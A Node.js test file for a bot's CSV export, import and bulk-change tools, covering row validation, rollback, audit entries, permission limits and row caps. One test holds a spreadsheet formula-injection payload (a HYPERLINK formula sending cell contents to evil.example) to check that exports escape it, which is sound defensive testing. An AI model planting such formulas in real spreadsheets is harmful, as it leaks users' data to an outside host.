import assert from "node:assert/strict";
import { mkdir, mkdtemp, readFile, rm, stat, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { parse } from "csv-parse/sync";
import { appsHome } from "../support/appsHome.mjs";
import { startBotRecords } from "../support/botRecords.mjs";
import { seedChat } from "../support/chatFixtures.mjs";
import { connectTestDatabase } from "../support/testDatabase.mjs";
import { cleanupStack } from "../support/cleanupStack.mjs";
import { queriesDuring } from "../support/queryCount.mjs";
import { buildAppTools } from "../../packages/bots/src/server/appTools.js";
import { botGateCtx, commandDataHandler, createBulkData } from "../../packages/bots/src/server/bulkData.js";

// A bot's bulk actions on a table (D-183): it exports records to a CSV in its files, imports a CSV's rows as new records
// and changes many records from a CSV with an id column, through the data gate as the bot: the person's access, every
// row checked before any is written, and each change audited.
assert.ok(process.env.TEST_DB_NAME?.trim(), "TEST_DB_NAME must identify a disposable test database.");
assert.equal(process.env.DB_NAME, process.env.TEST_DB_NAME, "DB_NAME must match the dedicated TEST_DB_NAME.");

test("bots export, import and change many records through CSV files", async (context) => {
  const knex = await connectTestDatabase();
  const cleanup = cleanupStack(context);
  cleanup.after(() => knex.destroy());
  const records = await startBotRecords(knex, cleanup);
  const home = await appsHome(cleanup, { slug: "apps-bulk", knex, records });
  const { apps, userId, workspaceId: homeId, workspace, options: call } = home;
  await knex("workspace_memberships").insert({ workspace_id: homeId, user_id: userId, role_sid: "owner", status: "active" }).onConflict(["workspace_id", "user_id"]).merge();
  const stamp = `${Date.now()}${Math.random().toString(36).slice(2, 6)}`;
  const kid = String((await knex("users").insert({ auth_provider: "test", auth_provider_user_sid: `kid-${stamp}`, email: `kid-${stamp}@example.com`, username: `kid${stamp}`, display_name: "Kid" }).returning("id"))[0].id);
  await knex("workspace_memberships").insert({ workspace_id: homeId, user_id: kid, role_sid: "member", status: "active" });
  cleanup.after(() => knex("users").where({ id: kid }).del());
  const [bot] = await knex("bots").insert({ made_by: userId, workspace_id: homeId, name: "Tess", color: "#1E86FC" }).returning("id");
  const botId = String(bot.id ?? bot);
  cleanup.after(() => knex("bots").where({ id: botId }).del());
  const chat = await seedChat(knex, { homeId, people: [userId, kid], bots: [botId] });

  // The bot's files: a folder of this test's own, read and written by path as the file store does.
  const dir = await mkdtemp(path.join(os.tmpdir(), "bulk-"));
  cleanup.after(() => rm(dir, { recursive: true, force: true }));
  const real = (wanted) => path.join(dir, wanted.replace(/^\/files\//u, ""));
  const saved = new Set();
  const attempted = [];
  const turn = (person) => buildAppTools({
    apps, directory: records.directory, call: person, botId, chatBotId: chat.chatBotIds.get(botId), userId, isBuilder: false,
    after: [], attempted, via: null, postLead: async () => {}, attempt: async () => ({}),
    // As the file store answers one (files.store.existingFile): its real path, its folder and its stat.
    fileAt: async (wanted) => ({ real: real(wanted), folder: "chat", stat: await stat(real(wanted)) }),
    writeFile: async (wanted, text) => {
      await mkdir(path.dirname(real(wanted)), { recursive: true });
      await writeFile(real(wanted), text);
      saved.add(wanted);
    }
  });
  const run = (tool, input) => tool.execute(input, {});
  await mkdir(real("/files/chat"), { recursive: true });
  const put = (name, rows) => writeFile(real(`/files/chat/${name}`), rows.map((row) => row.join(",")).join("\n"));
  const sheet = async (wanted) => parse(await readFile(real(wanted), "utf8"), { bom: true });
  const owner = { type: "person", id: String(userId), name: "Pat" };
  const { registry } = apps;
  await registry.createTable(owner, { key: "suppliers", fields: [{ key: "name", type: "text", required: true }, { key: "status", type: "choice", choices: ["Active", "Paused"] }, { key: "spend", type: "money" }] }, call);
  const tools = turn(call);
  const live = async () => (await apps.gate.read(home.ctx(owner), "suppliers", { page: { size: 200 } })).records;

  await test("an import checks every row first, and adds nothing when one fails", async () => {
    await put("bad.csv", [["Name", "status", "spend"], ["Acme", "Active", "1250.50"], ["", "Paused", "10"], ["Bolt", "Nope", "3"]]);
    const refused = await run(tools.dataImport, { table: "suppliers", path: "/files/chat/bad.csv" });
    assert.equal(refused.imported, 0);
    assert.deepEqual(refused.errors.map((error) => error.row), [3, 4], JSON.stringify(refused));
    assert.equal((await live()).length, 0);
  });

  await test("check_only checks a good file and adds nothing; then the import adds every row, audited as the bot", async () => {
    await put("good.csv", [["Name", "status", "spend", "notes"], ["Acme", "Active", "1250.50", "x"], ["Bolt", "Paused", "10", ""], ["Cog", "Active", "", ""]]);
    const checked = await run(tools.dataImport, { table: "suppliers", path: "/files/chat/good.csv", check_only: true });
    assert.deepEqual([checked.checked, checked.errors, checked.ignored], [3, [], ["notes"]], JSON.stringify(checked));
    assert.equal((await live()).length, 0);
    const done = await run(tools.dataImport, { table: "suppliers", path: "/files/chat/good.csv" });
    assert.equal(done.imported, 3, JSON.stringify(done));
    assert.ok(attempted.includes("data_import"), "an import counts as a change for the reply's check");
    const acme = (await live()).find((record) => Object.values(record).includes("Acme"));
    assert.ok(acme);
    const audit = await knex("audit_events").where({ workspace_id: homeId, action: "create" }).first();
    assert.deepEqual([audit.actor.type, audit.actor.name, audit.via.kind, audit.via.file], ["bot", "Tess", "import", "good.csv"]);
  });

  await test("an export writes every record by field name, which change many reads back", async () => {
    const exported = await run(tools.dataExport, { table: "suppliers", path: "/files/chat/out.csv" });
    assert.deepEqual([exported.status, exported.rows], ["exported", 3], JSON.stringify(exported));
    assert.ok(saved.has("/files/chat/out.csv"), "the file shows under the reply");
    const [header, ...rows] = await sheet("/files/chat/out.csv");
    assert.deepEqual(header, ["id", "name", "status", "spend"]);
    assert.deepEqual(rows.map((row) => row.slice(1)).sort(), [["Acme", "Active", "1250.5"], ["Bolt", "Paused", "10"], ["Cog", "Active", ""]]);
    const filtered = await run(tools.dataExport, { table: "suppliers", where: 'status == "Active"', path: "/files/chat/active.csv" });
    assert.equal(filtered.rows, 2);
    assert.deepEqual(await run(tools.dataExport, { table: "suppliers", where: 'stauts == "x"' }), { error: 'suppliers has no field "stauts" to filter on. Filter on one of name, status or spend.' });

    // Bolt becomes Active and keeps its spend (an empty cell changes nothing); Cog is marked obsolete.
    const byName = Object.fromEntries(rows.map((row) => [row[1], row[0]]));
    await put("change.csv", [["id", "status", "spend", "obsolete"], [byName.Bolt, "Active", "", ""], [byName.Cog, "", "", "yes"]]);
    const checked = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/change.csv", check_only: true });
    assert.deepEqual([checked.checked, checked.errors], [2, []], JSON.stringify(checked));
    const changed = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/change.csv" });
    assert.ok(attempted.includes("data_change_many"), "so does a change");
    assert.deepEqual([changed.changed, changed.obsolete, changed.errors], [1, 1, []], JSON.stringify(changed));
    const after = (await sheet((await run(tools.dataExport, { table: "suppliers", path: "/files/chat/after.csv" })).path)).slice(1);
    assert.deepEqual(after.map((row) => row.slice(1)).sort(), [["Acme", "Active", "1250.5"], ["Bolt", "Active", "10"]]);
  });

  await test("change many changes nothing when a row fails, and names it", async () => {
    const [, ...rows] = await sheet("/files/chat/after.csv");
    await put("broken.csv", [["id", "status"], [rows[0][0], "Paused"], ["999999999", "Paused"], ["", "Paused"]]);
    const noId = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/broken.csv" });
    assert.deepEqual(noId.errors, [{ row: 4, message: "It has no id." }]);
    await put("broken.csv", [["id", "status"], [rows[0][0], "Paused"], ["999999999", "Paused"]]);
    const refused = await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/broken.csv" });
    assert.deepEqual(refused.errors.map((error) => error.row), [3], JSON.stringify(refused));
    assert.ok((await live()).every((record) => !Object.values(record).includes("Paused")), "the first row's change was rolled back");
    assert.equal((await run(tools.dataChangeMany, { table: "suppliers", path: "/files/chat/good.csv" })).error, "The file needs an id column naming the record each row changes, as an export has.");
    await put("empty.csv", [["name"]]);
    assert.equal((await run(tools.dataImport, { table: "suppliers", path: "/files/chat/empty.csv" })).error, "The file has no rows under its header.");
  });

  await test("a bot works with the person's access: a table they may only read is exported, never changed (D-138)", async () => {
    await registry.createTable(owner, { key: "family", fields: [{ key: "name", type: "text", required: true }] }, call);
    await registry.chooseAccess(owner, "family", { read: "everyone", change: "managers" }, call);
    await registry.createTable(owner, { key: "secrets", fields: [{ key: "name", type: "text", required: true }] }, call);
    await registry.chooseAccess(owner, "secrets", { read: "managers", change: "managers" }, call);
    const kids = turn(home.memberOptions(kid, workspace));
    await put("family.csv", [["name"], ["Pat"]]);
    assert.equal((await run(kids.dataExport, { table: "family", path: "/files/chat/family-out.csv" })).status, "exported");
    const imported = await run(kids.dataImport, { table: "family", path: "/files/chat/family.csv" });
    assert.equal(imported.error, "The person you work for may read family but not change it, so nothing was added or changed.", "no import into a table they only read");
    assert.equal((await run(kids.dataChangeMany, { table: "family", path: "/files/chat/family.csv" })).error, "The person you work for may read family but not change it, so nothing was added or changed.", "no changes either");
    assert.deepEqual(await run(kids.dataExport, { table: "secrets" }), { error: "Secrets is private: only owners and admins can see its records." }, "nor an export of a table they can't read");
  });

  await test("a command's mercbot-data reaches the same actions, and no more rows than a command may write", async () => {
    const bulk = createBulkData({ apps, ctx: botGateCtx({ directory: records.directory, call, botId }).ctx, call });
    const handle = commandDataHandler(bulk);
    const listed = await handle({ method: "GET", path: "/tables" });
    assert.deepEqual(listed.json.tables.map((table) => table.table), ["suppliers", "family", "secrets"], JSON.stringify(listed));
    const exported = await handle({ method: "GET", path: "/tables/suppliers/export", query: { where: 'status == "Active"' } });
    assert.equal(exported.status, 200);
    assert.equal(parse(exported.text).length, 3, "a header and the two Active suppliers");
    const body = "name,status\nDent,Active\n";
    assert.deepEqual((await handle({ method: "POST", path: "/tables/suppliers/import", query: { check: "1" }, body })).json.checked, 1);
    assert.equal((await handle({ method: "POST", path: "/tables/suppliers/import", query: { file: "dent.csv" }, body })).json.imported, 1);
    const audit = await knex("audit_events").where({ workspace_id: homeId, action: "create" }).orderBy("id", "desc").first();
    assert.deepEqual([audit.actor.name, audit.via.file], ["Tess", "dent.csv"]);
    assert.equal((await handle({ method: "DELETE", path: "/tables/suppliers" })).status, 404);
    assert.equal((await handle({ method: "GET", path: "/tables/nope/export" })).status, 404);
    // The rows a command writes add up across its requests, and past its most nothing more is written.
    const capped = commandDataHandler(bulk, { rows: 3 });
    const importing = (csv) => capped({ method: "POST", path: "/tables/suppliers/import", body: csv });
    assert.equal((await importing("name\nE1\nE2\n")).json.imported, 2);
    const over = await importing("name\nE3\nE4\n");
    assert.deepEqual([over.status, over.json.error], [429, "This command may write 1 more rows, and the file has 2: run another command for the rest."]);
    assert.equal((await importing("name\nE3\n")).json.imported, 1);
  });

  await test("an export writes text a spreadsheet would run as a formula after a quote, and an import reads it back without", async () => {
    await registry.createTable(owner, { key: "remarks", fields: [{ key: "text", type: "text", required: true }] }, call);
    // (A record's text never starts with a tab or a carriage return: the gate trims them.)
    const risky = ["=HYPERLINK(\"https://evil.example/?\"&A1,\"Open\")", "+1+2", "-3", "@SUM(A1)", "plain", "'quoted"];
    for (const text of risky) await apps.gate.create(home.ctx(owner), "remarks", { text });
    const exported = await run(tools.dataExport, { table: "remarks", path: "/files/chat/remarks.csv" });
    assert.equal(exported.rows, risky.length);
    const cells = (await sheet("/files/chat/remarks.csv")).slice(1).map(([, text]) => text);
    assert.deepEqual(cells.sort(), [
      "'+1+2", "'-3", "'=HYPERLINK(\"https://evil.example/?\"&A1,\"Open\")", "'@SUM(A1)", "'quoted", "plain"
    ].sort());
    // The same file imported again holds the very same texts.
    const imported = await run(tools.dataImport, { table: "remarks", path: "/files/chat/remarks.csv" });
    assert.equal(imported.imported, risky.length, JSON.stringify(imported));
    const texts = (await apps.gate.read(home.ctx(owner), "remarks", { page: { size: 50 } })).records.map((record) => Object.values(record).find((value) => typeof value === "string" && risky.includes(value)));
    assert.deepEqual(texts.sort(), [...risky, ...risky].sort());
  });

  await test("many rows go in pages, and an export's statements follow its pages, not its rows", async () => {
    await registry.createTable(owner, { key: "contacts", fields: [{ key: "name", type: "text", required: true }] }, call);
    await put("many.csv", [["name"], ...Array.from({ length: 1200 }, (_value, index) => [`Person ${index}`])]);
    assert.equal((await run(tools.dataImport, { table: "contacts", path: "/files/chat/many.csv" })).imported, 1200);
    for (const [key, count] of [["few", 100], ["pair", 200]]) {
      await registry.createTable(owner, { key, fields: [{ key: "name", type: "text", required: true }] }, call);
      await put(`${key}.csv`, [["name"], ...Array.from({ length: count }, (_value, index) => [`Person ${index}`])]);
      await run(tools.dataImport, { table: key, path: `/files/chat/${key}.csv` });
    }
    // Pages of 200, read until one comes short: 100 records take one read, 200 two (the second empty), 1,200 seven. Each
    // read past the first costs what the second did, however many records the table holds.
    const small = await queriesDuring(knex, () => run(tools.dataExport, { table: "few", path: "/files/chat/few-out.csv" }));
    const two = await queriesDuring(knex, () => run(tools.dataExport, { table: "pair", path: "/files/chat/pair-out.csv" }));
    let big = null;
    const many = await queriesDuring(knex, async () => (big = await run(tools.dataExport, { table: "contacts", path: "/files/chat/many-out.csv" })));
    assert.equal(big.rows, 1200);
    assert.equal(many - small, 6 * (two - small), `${many} statements for 1,200 records, ${two} for 200, ${small} for 100`);

    // A change reads the records it names, their links and checks once, and writes them together: the same statements
    // for 1 changed row as for 100, whatever the table holds (1,200 here).
    const rows = (await sheet("/files/chat/many-out.csv")).slice(1);
    const changeOf = async (count, name) => {
      await put(name, [["id", "name"], ...rows.slice(0, count).map(([id], index) => [id, `Changed ${name} ${index}`])]);
      let result = null;
      const statements = await queriesDuring(knex, async () => (result = await run(tools.dataChangeMany, { table: "contacts", path: `/files/chat/${name}` })));
      assert.equal(result.changed, count, JSON.stringify(result));
      return statements;
    };
    const one = await changeOf(1, "one.csv");
    const ten = await changeOf(10, "ten.csv");
    const hundred = await changeOf(100, "hundred.csv");
    assert.deepEqual([ten, hundred], [one, one], `${hundred} statements for 100 changed rows, ${ten} for 10, ${one} for 1`);
  });
});
